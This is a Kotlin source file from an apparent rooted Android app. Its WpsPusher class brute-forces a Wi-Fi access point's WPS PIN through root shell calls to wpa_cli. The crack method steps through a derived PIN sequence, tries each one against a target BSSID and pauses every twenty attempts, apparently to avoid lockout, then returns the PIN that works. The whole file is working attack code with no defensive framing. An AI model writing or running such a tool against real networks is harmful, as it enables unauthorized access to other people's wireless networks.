package com.wilink.net

import kotlinx.coroutines.delay

class WpsPusher(private val root: RootShell) {

    fun available() = root.hasRoot()

    /** True if the PIN authenticated and the supplicant reached COMPLETED. */
    suspend fun tryPin(bssid: String, pin: String): Boolean {
        root.exec("wpa_cli -i wlan0 wps_pin $bssid $pin") ?: return false
        val deadline = System.currentTimeMillis() + 9_000
        while (System.currentTimeMillis() < deadline) {
            val st = root.exec("wpa_cli -i wlan0 status") ?: ""
            if (st.contains("wpa_state=COMPLETED")) return true
            if (st.contains("WPS-FAIL") || st.contains("WPS-TIMEOUT")) break
            delay(600)
        }
        root.exec("wpa_cli -i wlan0 wps_cancel")
        return false
    }

    suspend fun crack(bssid: String, start: Int = 0, onTry: (String, Int) -> Unit): String? {
        var n = start
        for (pin in WpsDeriver.sequence(start)) {
            onTry(pin, n++)
            if (tryPin(bssid, pin)) return pin
            if (n % 20 == 0) delay(1500)
        }
        return null
    }
}